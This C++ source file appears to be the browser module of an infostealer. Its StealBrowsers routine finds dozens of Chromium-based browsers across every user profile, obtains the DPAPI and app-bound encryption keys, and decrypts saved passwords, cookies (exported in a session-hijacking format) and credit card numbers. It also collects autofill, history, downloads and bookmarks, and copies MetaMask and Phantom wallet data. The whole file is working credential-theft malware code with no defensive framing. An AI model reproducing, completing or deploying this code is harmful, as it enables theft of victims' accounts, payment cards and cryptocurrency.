#include "browser.h"
#include "minidb.h"
#include "minijson.h"
#include "inject.h"
#include "fhandle.h"
#include "../utils/crypto.h"
#include "../utils/str.h"
#include <windows.h>
#include <filesystem>
#include <fstream>
#include <algorithm>
#include <ctime>

namespace fs = std::filesystem;

#pragma comment(lib, "advapi32.lib")

struct Keys {
    std::vector<uint8_t> v10;
    std::vector<uint8_t> v20;
    bool has10 = false;
    bool has20 = false;
};

static std::string Env(const wchar_t* name) {
    wchar_t b[32767];
    DWORD n = GetEnvironmentVariableW(name, b, 32767);
    if (!n || n >= 32767) return {};
    return WideToUtf8(std::wstring(b, n));
}

static std::string Lower(std::string s) {
    for (auto& c : s) c = (char)tolower((unsigned char)c);
    return s;
}

static std::string Clean(std::string s) {
    for (auto& c : s) {
        if (c == '\r' || c == '\n' || c == '\t') c = ' ';
    }
    return s;
}

static std::string FmtTs(long long unix) {    if (unix <= 0) return "-";
    time_t t = (time_t)unix;
    struct tm* g = gmtime(&t);
    if (!g) return "-";
    char b[32];
    snprintf(b, sizeof(b), "%04d-%02d-%02d %02d:%02d:%02d", g->tm_year + 1900,
             g->tm_mon + 1, g->tm_mday, g->tm_hour, g->tm_min, g->tm_sec);
    return b;
}

static bool HasFile(const std::string& p) {
    std::error_code ec;
    return fs::is_regular_file(p, ec);
}

struct PathEntry {
    const char* name;
    int scope;
    const char* rel;
};

static const PathEntry kPaths[] = {
    {"chrome", 0, "Google\\Chrome\\User Data"},
    {"chrome-beta", 0, "Google\\Chrome Beta\\User Data"},
    {"chrome-dev", 0, "Google\\Chrome Dev\\User Data"},
    {"chrome-sxs", 0, "Google\\Chrome SxS\\User Data"},
    {"edge", 0, "Microsoft\\Edge\\User Data"},
    {"edge-beta", 0, "Microsoft\\Edge Beta\\User Data"},
    {"edge-dev", 0, "Microsoft\\Edge Dev\\User Data"},
    {"brave", 0, "BraveSoftware\\Brave-Browser\\User Data"},
    {"brave-beta", 0, "BraveSoftware\\Brave-Browser-Beta\\User Data"},
    {"brave-nightly", 0, "BraveSoftware\\Brave-Browser-Nightly\\User Data"},
    {"vivaldi", 0, "Vivaldi\\User Data"},
    {"yandex", 0, "Yandex\\YandexBrowser\\User Data"},
    {"opera", 1, "Opera Software\\Opera Stable"},
    {"opera-gx", 1, "Opera Software\\Opera GX Stable"},
    {"opera-beta", 1, "Opera Software\\Opera Next"},
    {"opera-developer", 1, "Opera Software\\Opera Developer"},
    {"iridium", 0, "Iridium\\User Data"},
    {"chromium", 0, "Chromium\\User Data"},
    {"slimjet", 0, "Slimjet\\User Data"},
    {"epic", 0, "Epic Privacy Browser\\User Data"},
    {"amigo", 0, "Amigo\\User Data"},
    {"torch", 0, "Torch\\User Data"},
    {"kometa", 0, "Kometa\\User Data"},
    {"orbitum", 0, "Orbitum\\User Data"},
    {"cent", 0, "CentBrowser\\User Data"},
    {"7star", 0, "7Star\\7Star\\User Data"},
    {"sputnik", 0, "Sputnik\\Sputnik\\User Data"},
    {"uran", 0, "uCozMedia\\Uran\\User Data"},
    {"coccoc", 0, "CocCoc\\Browser\\User Data"},
    {"superbird", 0, "Superbird\\User Data"},
    {"dragon", 0, "Comodo\\Dragon\\User Data"},
    {"whale", 0, "Naver\\Naver Whale\\User Data"},
    {"avast", 0, "AVAST Software\\Browser\\User Data"},
    {"avg", 0, "AVG\\Browser\\User Data"},
    {"ccleaner", 0, "CCleaner\\CCleaner Browser\\User Data"},
    {"ghostery", 0, "Ghostery\\User Data"},
    {"helium", 0, "imput\\Helium\\User Data"},
    {"arc", 0, "Arc\\User Data"},
    {"sidekick", 0, "Sidekick\\User Data"},
    {"opera-crypto", 1, "Opera Software\\Opera Crypto Stable"},
    {"opera-air", 1, "Opera Software\\Opera Air Stable"},
    {"maxthon", 0, "Maxthon\\User Data"},
    {"qqbrowser", 0, "Tencent\\QQBrowser\\User Data"},
    {"360chrome", 0, "360Chrome\\Chrome\\User Data"},
    {"sogou", 0, "Sogou\\User Data"},
    {"thorium", 0, "Thorium\\User Data"},
    {"comet", 0, "Perplexity\\Comet\\User Data"},
    {"dia", 0, "Dia\\User Data"},
};

static void UserRoots(std::vector<std::string>& locals, std::vector<std::string>& roams) {
    std::string cl = Env(L"LOCALAPPDATA");
    std::string cr = Env(L"APPDATA");
    if (!cl.empty()) locals.push_back(cl);
    if (!cr.empty()) roams.push_back(cr);
    std::error_code ec;
    fs::directory_iterator it("C:\\Users", ec);
    if (ec) return;
    for (auto& e : it) {
        std::error_code ec2;
        if (!e.is_directory(ec2) || ec2) continue;
        std::string n = e.path().filename().string();
        std::string nl = Lower(n);
        if (nl == "public" || nl == "default" || nl == "default user"
            || nl == "all users" || nl.empty())
            continue;
        std::string l = e.path().string() + "\\AppData\\Local";
        std::string r = e.path().string() + "\\AppData\\Roaming";
        std::error_code ec3;
        if (fs::is_directory(l, ec3)) locals.push_back(l);
        if (fs::is_directory(r, ec3)) roams.push_back(r);
    }
    std::sort(locals.begin(), locals.end());
    locals.erase(std::unique(locals.begin(), locals.end()), locals.end());
    std::sort(roams.begin(), roams.end());
    roams.erase(std::unique(roams.begin(), roams.end()), roams.end());
}

static void AddFound(std::vector<std::pair<std::string, std::string>>& found,
                     const std::string& name, const std::string& path) {
    std::string lp = Lower(path);
    for (auto& kv : found) {
        if (Lower(kv.second) == lp) return;
    }
    std::string key = name;
    bool clash = false;
    for (auto& kv : found) {
        if (kv.first == key) {
            clash = true;
            break;
        }
    }
    if (clash) key += "_" + std::to_string(found.size());
    found.emplace_back(key, path);
}

static std::string RegStr(HKEY root, const std::wstring& sub, const wchar_t* val) {
    HKEY h;
    std::string out;
    if (RegOpenKeyExW(root, sub.c_str(), 0, KEY_READ, &h) == ERROR_SUCCESS) {
        wchar_t b[1024];
        DWORD cb = sizeof(b), t = 0;
        if (RegQueryValueExW(h, val, nullptr, &t, (LPBYTE)b, &cb) == ERROR_SUCCESS
            && (t == REG_SZ || t == REG_EXPAND_SZ))
            out = WideToUtf8(std::wstring(b, cb / 2));
        RegCloseKey(h);
    }
    size_t z = out.find((char)0);
    if (z != std::string::npos) out.resize(z);
    return out;
}

static void ScanRegistry(std::vector<std::pair<std::string, std::string>>& found) {
    HKEY hives[] = {HKEY_CURRENT_USER, HKEY_LOCAL_MACHINE, HKEY_LOCAL_MACHINE};
    const wchar_t* bases[] = {L"Software", L"Software", L"Software\\WOW6432Node"};
    for (int hi = 0; hi < 3; hi++) {
        HKEY bk;
        if (RegOpenKeyExW(hives[hi], bases[hi], 0, KEY_READ, &bk) != ERROR_SUCCESS) continue;
        DWORD nv = 0;
        if (RegQueryInfoKeyW(bk, nullptr, nullptr, nullptr, &nv, nullptr, nullptr,
                             nullptr, nullptr, nullptr, nullptr, nullptr) != ERROR_SUCCESS) {
            RegCloseKey(bk);
            continue;
        }
        for (DWORD i = 0; i < nv; i++) {
            wchar_t vendor[256];
            DWORD vl = 256;
            if (RegEnumKeyExW(bk, i, vendor, &vl, nullptr, nullptr, nullptr, nullptr)
                != ERROR_SUCCESS)
                continue;
            HKEY vk;
            if (RegOpenKeyExW(bk, vendor, 0, KEY_READ, &vk) != ERROR_SUCCESS) continue;
            DWORD np = 0;
            if (RegQueryInfoKeyW(vk, nullptr, nullptr, nullptr, &np, nullptr, nullptr,
                                 nullptr, nullptr, nullptr, nullptr, nullptr)
                == ERROR_SUCCESS) {
                for (DWORD j = 0; j < np; j++) {
                    wchar_t prod[256];
                    DWORD pl = 256;
                    if (RegEnumKeyExW(vk, j, prod, &pl, nullptr, nullptr, nullptr,
                                      nullptr) != ERROR_SUCCESS)
                        continue;
                    std::wstring sub = std::wstring(bases[hi]) + L"\\" + vendor + L"\\" + prod;
                    std::string ud = RegStr(hives[hi], sub, L"UserDataDir");
                    if (!ud.empty() && HasFile(ud + "\\Local State")) {
                        std::string key = "reg-" + Lower(WideToUtf8(vendor)) + "-"
                                        + Lower(WideToUtf8(prod));
                        if (key.size() > 48) key.resize(48);
                        AddFound(found, key, ud);
                    }
            }
            RegCloseKey(vk);
        }
        RegCloseKey(bk);
    }
}
}

// Apps Electron/no-navegador que tambien traen "Local State" y ensucian el log
// (scan-spotify, scan-code, scan-discord, ...). Comparacion exacta en minusculas,
// salvo discord* que cubre "discord" y "discord-token-client".
static bool ScanDenied(const std::string& lowerName) {
    if (lowerName == "code" || lowerName == "code - insiders" || lowerName == "cursor"
        || lowerName == "windsurf" || lowerName == "slack" || lowerName == "spotify"
        || lowerName == "exodus" || lowerName == "gemini" || lowerName == "lunarclient"
        || lowerName == "xillen-stealer-builder" || lowerName == "intel-checker-v2"
        || lowerName == "microsoft teams" || lowerName == "teams" || lowerName == "figma"
        || lowerName == "postman" || lowerName == "notion" || lowerName == "obsidian"
        || lowerName == "twitch" || lowerName == "zoom" || lowerName == "skype"
        || lowerName == "telegram desktop" || lowerName == "whatsapp" || lowerName == "signal"
        || lowerName == "steam" || lowerName == "github desktop" || lowerName == "atom")
        return true;
    if (lowerName.rfind("discord", 0) == 0) return true;
    if (lowerName.find("lunarclient") != std::string::npos) return true;
    if (lowerName.find("xillen") != std::string::npos) return true;
    if (lowerName.find("intel-checker") != std::string::npos) return true;
    if (lowerName.find("spotify") != std::string::npos) return true;
    if (lowerName.find("exodus") != std::string::npos) return true;
    return false;
}

static void ScanFilesystem(const std::vector<std::string>& roots,
                           std::vector<std::pair<std::string, std::string>>& found) {
    for (auto& r : roots) {
        std::error_code ec;
        fs::directory_iterator it(r, ec);
        if (ec) continue;
        for (auto& e : it) {
            std::error_code ec2;
            if (!e.is_directory(ec2) || ec2) continue;
            std::string base = e.path().string();
            std::string n = Lower(e.path().filename().string());
            if (ScanDenied(n)) continue;
            if (HasFile(base + "\\Local State"))
                AddFound(found, "scan-" + n, base);
            else if (HasFile(base + "\\User Data\\Local State"))
                AddFound(found, "scan-" + n, base + "\\User Data");
        }
    }
}

static std::vector<std::pair<std::string, std::string>> Discover() {
    std::vector<std::pair<std::string, std::string>> found;
    std::vector<std::string> locals, roams;
    UserRoots(locals, roams);
    for (auto& l : locals) {
        for (auto& e : kPaths) {
            if (e.scope != 0) continue;
            std::string full = l + "\\" + e.rel;
            if (HasFile(full + "\\Local State")) AddFound(found, e.name, full);
        }
    }
    for (auto& r : roams) {
        for (auto& e : kPaths) {
            if (e.scope != 1) continue;
            std::string full = r + "\\" + e.rel;
            if (HasFile(full + "\\Local State")) AddFound(found, e.name, full);
        }
    }
    ScanRegistry(found);
    ScanFilesystem(locals, found);
    ScanFilesystem(roams, found);
    return found;
}

static std::string CookieDb(const std::string& profile) {
    if (HasFile(profile + "\\Network\\Cookies")) return profile + "\\Network\\Cookies";
    if (HasFile(profile + "\\Cookies")) return profile + "\\Cookies";
    return {};
}

static std::vector<std::string> Profiles(const std::string& base) {
    std::vector<std::string> o;
    std::error_code ec;
    fs::directory_iterator it(base, ec);
    if (!ec) {
        for (auto& e : it) {
            std::error_code ec2;
            if (!e.is_directory(ec2) || ec2) continue;
            std::string n = e.path().filename().string();
            if (n == "Default" || n == "Guest Profile" || n == "System Profile"
                || n.rfind("Profile ", 0) == 0)
                o.push_back(e.path().string());
            else if (HasFile(e.path().string() + "\\Cookies")
                     || HasFile(e.path().string() + "\\Network\\Cookies"))
                o.push_back(e.path().string());
        }
    }
    if (o.empty() && !CookieDb(base).empty()) o.push_back(base);
    if (o.empty()) o.push_back(base + "\\Default");
    return o;
}

static std::string LoginDb(const std::string& profile) {
    if (HasFile(profile + "\\Login Data")) return profile + "\\Login Data";
    if (HasFile(profile + "\\Network\\Login Data")) return profile + "\\Network\\Login Data";
    return {};
}

static bool OpenDb(const std::string& db, const std::vector<DWORD>& pids, MiniDb& d) {
    if (d.open(db)) return true;
    if (pids.empty()) return false;
    std::vector<uint8_t> buf;
    if (!ReadLockedFile(pids, db, buf)) return false;
    return d.openMem(buf);
}

static bool DecVal(const std::vector<uint8_t>& blob, const Keys& k, std::string& out) {
    out.clear();
    bool v10b = blob.size() >= 3 && blob[0] == 'v' && blob[1] == '1' && blob[2] == '0';
    bool v20b = blob.size() >= 3 && blob[0] == 'v' && blob[1] == '2' && blob[2] == '0';
    if (v10b && k.has10 && AesGcmDecrypt(k.v10, blob, out) && !out.empty()) return true;
    if (v20b && k.has20 && AesGcmDecrypt(k.v20, blob, out) && !out.empty()) return true;
    if (!v10b && !v20b && DpapiDecryptBlob(blob, out) && !out.empty()) return true;
    return false;
}

static std::string CellText(const Cell& c) {
    if (c.k == 3) return c.t;
    if (c.k == 1) return std::to_string(c.i);
    if (c.k == 2) {
        char b[32];
        snprintf(b, sizeof(b), "%f", c.f);
        return b;
    }
    return {};
}

static long long CellInt(const Cell& c) {
    return c.k == 1 ? c.i : 0;
}

static std::vector<uint8_t> CellBlob(const Cell& c) {
    if (c.k == 4) return c.b;
    if (c.k == 3) return std::vector<uint8_t>(c.t.begin(), c.t.end());
    return {};
}

static const long long kChromeEpoch = 11644473600LL;

static bool TextSafe(const std::string& s) {
    size_t i = 0, n = s.size();
    while (i < n) {
        unsigned char c = s[i];
        if (c < 0x20 || c == 0x7F) return false;
        if (c < 0x80) {
            i++;
            continue;
        }
        size_t need;
        uint32_t mn;
        if ((c & 0xE0) == 0xC0) {
            need = 1;
            mn = 0x80;
        } else if ((c & 0xF0) == 0xE0) {
            need = 2;
            mn = 0x800;
        } else if ((c & 0xF8) == 0xF0) {
            need = 3;
            mn = 0x10000;
        } else {
            return false;
        }
        if (i + need >= n) return false;
        uint32_t cp = c & (0xFFu >> (need + 2));
        for (size_t k = 1; k <= need; k++) {
            unsigned char d = s[i + k];
            if ((d & 0xC0) != 0x80) return false;
            cp = (cp << 6) | (d & 0x3F);
        }
        if (cp < mn || cp > 0x10FFFF || (cp >= 0xD800 && cp <= 0xDFFF)) return false;
        i += 1 + need;
    }
    return true;
}

static void ExtractCookies(const std::string& profile, const Keys& k,
                           const std::vector<DWORD>& pids, std::string& out, long& n,
                           long& nskip) {
    std::string db = CookieDb(profile);
    if (db.empty()) return;
    MiniDb d;
    if (!OpenDb(db, pids, d)) return;
    std::vector<std::string> all;
    if (!d.columns("cookies", all)) return;
    std::vector<std::string> sel = {"host_key", "name", "encrypted_value"};
    const char* opt[] = {"path", "expires_utc", "is_secure", "is_httponly"};
    std::vector<std::string> present;
    for (auto o : opt) {
        for (auto& c : all) {
            if (Lower(c) == o) {
                sel.push_back(c);
                present.push_back(o);
                break;
            }
        }
    }
    std::vector<std::vector<Cell>> rows;
    if (!d.select("cookies", sel, rows)) return;
    for (auto& r : rows) {
        std::vector<uint8_t> enc = CellBlob(r[2]);
        if (enc.empty()) continue;
        std::string val;
        if (!DecVal(enc, k, val)) continue;
        std::string host = Clean(CellText(r[0]));
        std::string name = Clean(CellText(r[1]));
        val = Clean(val);
        if (host.empty() || name.empty() || val.empty()) continue;
        if (!TextSafe(host) || !TextSafe(name)) {
            nskip++;
            continue;
        }
        if (!TextSafe(val) && val.size() > 32) {
            std::string suf = val.substr(32);
            if (!suf.empty() && TextSafe(suf)) val = suf;
        }
        if (!TextSafe(val)) {
            nskip++;
            continue;
        }
        std::string path = "/";
        long long exp = 0;
        bool sec = true;
        bool http = false;
        for (size_t i = 0; i < present.size(); i++) {
            const Cell& c = r[3 + i];
            if (present[i] == "path") {
                std::string p = CellText(c);
                if (!p.empty()) path = p;
            } else if (present[i] == "expires_utc") {
                long long e = CellInt(c);
                if (e > 0) exp = e / 1000000LL - kChromeEpoch;
            } else if (present[i] == "is_secure") {
                sec = CellInt(c) != 0;
            } else if (present[i] == "is_httponly") {
                http = CellInt(c) != 0;
            }
        }
        if (exp <= 0) exp = (long long)time(nullptr) + 31536000LL;
        out += http ? "#HttpOnly_" : "";
        out += host;
        out += '\t';
        out += (!host.empty() && host[0] == '.') ? "TRUE" : "FALSE";
        out += '\t';
        out += path;
        out += '\t';
        out += sec ? "TRUE" : "FALSE";
        out += '\t';
        out += std::to_string(exp);
        out += '\t';
        out += name;
        out += '\t';
        out += val;
        out += '\n';
        n++;
    }
}

static void ExtractPasswords(const std::string& profile, const Keys& k,
                             const std::string& bname, const std::vector<DWORD>& pids,
                             std::string& out, long& n) {
    std::string db = LoginDb(profile);
    if (db.empty()) return;
    MiniDb d;
    if (!OpenDb(db, pids, d)) return;
    std::vector<std::vector<Cell>> rows;
    if (!d.select("logins", {"origin_url", "username_value", "password_value"}, rows)) return;
    for (auto& r : rows) {
        std::string user = Clean(CellText(r[1]));
        std::vector<uint8_t> enc = CellBlob(r[2]);
        if (user.empty() || enc.empty()) continue;
        std::string pw;
        if (!DecVal(enc, k, pw)) continue;
        out += "[" + bname + "] " + Clean(CellText(r[0])) + " | " + user + " | " + Clean(pw) + "\n";
        n++;
    }
}

static void ExtractCards(const std::string& profile, const Keys& k,
                         const std::vector<DWORD>& pids, std::string& out, long& n) {
    std::string db = profile + "\\Web Data";
    if (!HasFile(db)) return;
    MiniDb d;
    if (!OpenDb(db, pids, d)) return;
    std::vector<std::vector<Cell>> rows;
    if (!d.select("credit_cards", {"name_on_card", "expiration_month", "expiration_year",
                                   "card_number_encrypted", "origin"},
                  rows))
        return;
    for (auto& r : rows) {
        std::string name = Clean(CellText(r[0]));
        std::vector<uint8_t> enc = CellBlob(r[3]);
        std::string num;
        if (!enc.empty()) DecVal(enc, k, num);
        num = Clean(num);
        if (num.empty() && name.empty()) continue;
        out += name + " | " + num + " | " + CellText(r[1]) + "/" + CellText(r[2]) + " | "
             + Clean(CellText(r[4])) + "\n";
        n++;
    }
}

struct AutoRow {
    std::string field;
    std::string value;
    long long count;
};

static void ExtractAutofill(const std::string& profile, const std::vector<DWORD>& pids,
                            std::string& out, long& n) {
    std::string db = profile + "\\Web Data";
    if (!HasFile(db)) return;
    MiniDb d;
    if (!OpenDb(db, pids, d)) return;
    std::vector<std::vector<Cell>> rows;
    if (!d.select("autofill", {"name", "value", "count"}, rows)) return;
    std::vector<AutoRow> v;
    for (auto& r : rows) {
        std::string f = Clean(CellText(r[0]));
        std::string val = Clean(CellText(r[1]));
        if (f.empty() || val.empty()) continue;
        v.push_back({f, val, CellInt(r[2])});
    }
    std::sort(v.begin(), v.end(), [](const AutoRow& a, const AutoRow& b) {
        return a.count > b.count;
    });
    for (size_t i = 0; i < v.size() && i < 1000; i++) {
        out += v[i].field + " = " + v[i].value + " (x" + std::to_string(v[i].count) + ")\n";
        n++;
    }
}

struct HistRow {
    std::string url;
    std::string title;
    long long visits;
    long long ts;
};

static void ExtractHistory(const std::string& profile, const std::vector<DWORD>& pids,
                           std::string& out, long& n) {
    std::string db = profile + "\\History";
    if (!HasFile(db)) return;
    MiniDb d;
    if (!OpenDb(db, pids, d)) return;
    std::vector<std::vector<Cell>> rows;
    if (!d.select("urls", {"url", "title", "visit_count", "last_visit_time"}, rows)) return;
    std::vector<HistRow> v;
    for (auto& r : rows) {
        std::string u = Clean(CellText(r[0]));
        if (u.empty()) continue;
        long long lv = CellInt(r[3]);
        long long ts = lv ? (lv / 1000000LL - kChromeEpoch) : 0;
        if (ts < 0) ts = 0;
        v.push_back({u, Clean(CellText(r[1])), CellInt(r[2]), ts});
    }
    std::sort(v.begin(), v.end(), [](const HistRow& a, const HistRow& b) {
        return a.ts > b.ts;
    });
    for (size_t i = 0; i < v.size() && i < 2000; i++) {
        out += "[" + FmtTs(v[i].ts) + "] [x" + std::to_string(v[i].visits) + "] " + v[i].url;
        if (!v[i].title.empty()) out += " :: " + v[i].title;
        out += "\n";
        n++;
    }
}

static void ExtractDownloads(const std::string& profile, const std::vector<DWORD>& pids,
                             std::string& out, long& n) {
    std::string db = profile + "\\History";
    if (!HasFile(db)) return;
    MiniDb d;
    if (!OpenDb(db, pids, d)) return;
    std::vector<std::vector<Cell>> rows;
    if (!d.select("downloads", {"target_path", "tab_url", "total_bytes", "start_time",
                                "mime_type"},
                  rows))
        return;
    struct DlRow {
        std::string path;
        std::string url;
        long long size;
        long long ts;
        std::string mime;
    };
    std::vector<DlRow> v;
    for (auto& r : rows) {
        long long st = CellInt(r[3]);
        long long ts = st ? (st / 1000000LL - kChromeEpoch) : 0;
        if (ts < 0) ts = 0;
        v.push_back({Clean(CellText(r[0])), Clean(CellText(r[1])), CellInt(r[2]), ts,
                     Clean(CellText(r[4]))});
    }
    std::sort(v.begin(), v.end(), [](const DlRow& a, const DlRow& b) { return a.ts > b.ts; });
    for (size_t i = 0; i < v.size() && i < 500; i++) {
        out += "[" + FmtTs(v[i].ts) + "] " + v[i].path + " <= " + v[i].url + " ("
             + std::to_string(v[i].size) + " bytes) [" + v[i].mime + "]\n";
        n++;
    }
}

static void WalkBookmarks(const J& node, const std::string& folder, std::string& out, long& n) {
    if (node.t == 6) {
        const J* tp = JGet(node, "type");
        const J* nm = JGet(node, "name");
        std::string name = (nm && nm->t == 4) ? nm->s : folder;
        if (tp && tp->t == 4 && tp->s == "url") {
            const J* u = JGet(node, "url");
            if (u && u->t == 4 && !u->s.empty()) {
                out += "[" + folder + "] " + Clean(name) + " -> " + Clean(u->s) + "\n";
                n++;
            }
        }
        const J* ch = JGet(node, "children");
        if (ch && ch->t == 5) {
            for (auto& c : ch->a) WalkBookmarks(c, name, out, n);
        }
        for (auto& kv : node.o) {
            if (kv.first == "children" || kv.first == "meta_info" || kv.first == "sync_metadata")
                continue;
            if (kv.second.t == 6 && kv.first != "type" && kv.first != "name"
                && kv.first != "url")
                WalkBookmarks(kv.second, kv.first, out, n);
        }
    }
}

static void ExtractBookmarks(const std::string& profile, std::string& out, long& n) {
    std::string f = profile + "\\Bookmarks";
    if (!HasFile(f)) return;
    std::ifstream in(f, std::ios::binary);
    if (!in) return;
    std::string body((std::istreambuf_iterator<char>(in)), std::istreambuf_iterator<char>());
    J root;
    if (!JParse(body, root)) return;
    const J* roots = JGet(root, "roots");
    if (roots) WalkBookmarks(*roots, "", out, n);
}

static const char* kWalletExts[][2] = {
    {"metamask", "nkbihfbeogaeaoehlefnkodbefgpgknn"},
    {"phantom", "bfnaelmomeimhlpmgdpogclmkbllkmhke"},
};

static void ExtractWallets(const std::string& profile, const std::string& bname,
                           std::vector<BrowserFile>& wfiles) {
    if (wfiles.size() >= 8) return;
    for (auto& w : kWalletExts) {
        std::string dir = profile + "\\Local Extension Settings\\" + w[1];
        std::error_code ec;
        fs::directory_iterator it(dir, ec);
        if (ec) continue;
        for (auto& e : it) {
            if (wfiles.size() >= 8) return;
            std::error_code ec2;
            if (!e.is_regular_file(ec2) || ec2) continue;
            std::string ext = Lower(e.path().extension().string());
            if (ext != ".ldb" && ext != ".log") continue;
            std::error_code ec3;
            auto sz = fs::file_size(e.path(), ec3);
            if (ec3 || sz == 0 || sz > 3 * 1024 * 1024) continue;
            std::ifstream f(e.path(), std::ios::binary);
            if (!f) continue;
            std::string data((std::istreambuf_iterator<char>(f)), std::istreambuf_iterator<char>());
            if (data.empty()) continue;
            BrowserFile bf;
            bf.name = std::string("wallet_") + bname + "_" + w[0] + "_"
                    + e.path().filename().string();
            bf.data = std::move(data);
            wfiles.push_back(std::move(bf));
        }
    }
}

BrowserOut StealBrowsers() {
    BrowserOut o;
    std::vector<std::pair<std::string, std::string>> browsers = Discover();
    for (auto& kv : browsers) {
        const std::string& bname = kv.first;
        const std::string& base = kv.second;
        Keys k;
        k.has10 = DpapiMasterKey(base, k.v10);
        std::vector<uint8_t> ab = StealAppBoundKey(base, bname);
        if (ab.size() == 32) {
            k.v20 = ab;
            k.has20 = true;
        }
        if (!k.has10 && !k.has20) continue;
        BrowserData it;
        it.name = bname;
        std::vector<DWORD> pids;
        TokenPids(DirToken(base), pids);
        bool touched = false;
        std::vector<BrowserFile> wfiles;
        for (auto& prof : Profiles(base)) {
            long n0 = 0;
            ExtractPasswords(prof, k, bname, pids, it.passwords, n0);
            it.npw += n0;
            n0 = 0;
            long ns0 = 0;
            ExtractCookies(prof, k, pids, it.cookies, n0, ns0);
            it.nck += n0;
            it.nskip += ns0;
            n0 = 0;
            ExtractCards(prof, k, pids, it.cards, n0);
            it.ncard += n0;
            n0 = 0;
            ExtractHistory(prof, pids, it.history, n0);
            it.nhist += n0;
            n0 = 0;
            ExtractDownloads(prof, pids, it.downloads, n0);
            it.ndl += n0;
            n0 = 0;
            ExtractBookmarks(prof, it.bookmarks, n0);
            it.nbm += n0;
            n0 = 0;
            ExtractAutofill(prof, pids, it.autofill, n0);
            it.nauto += n0;
            ExtractWallets(prof, bname, wfiles);
            touched = true;
        }
        if (touched) {
            it.wallets = std::move(wfiles);
            o.npw += it.npw;
            o.nck += it.nck;
            o.ncard += it.ncard;
            o.nskip += it.nskip;
            o.nhist += it.nhist;
            o.ndl += it.ndl;
            o.nbm += it.nbm;
            o.nauto += it.nauto;
            o.items.push_back(std::move(it));
        }
    }
    if (o.items.empty()) {
        o.summary = "\xF0\x9F\x8C\x90" "Browsers" "\xF0\x9F\x8C\x90" "\n"
                    "  \xE2\x80\xA2" " No browser data found";
        return o;
    }
    o.nbrowsers = (int)o.items.size();
    std::string r = "\xF0\x9F\x8C\x90" "Browsers" "\xF0\x9F\x8C\x90" "\n";
    for (auto& s : o.items) {
        r += "  \xE2\x80\xA2" " " + s.name + ": " + std::to_string(s.npw) + " passwords, "
           + std::to_string(s.nck) + " cookies, " + std::to_string(s.ncard) + " cards\n";
    }
    r += "  \xE2\x80\xA2" " Totals: " + std::to_string(o.nbrowsers) + " browsers, "
       + std::to_string(o.npw) + " passwords, " + std::to_string(o.nck) + " cookies, "
       + std::to_string(o.ncard) + " cards, " + std::to_string(o.nhist) + " history";
    o.summary = r;
    return o;
}
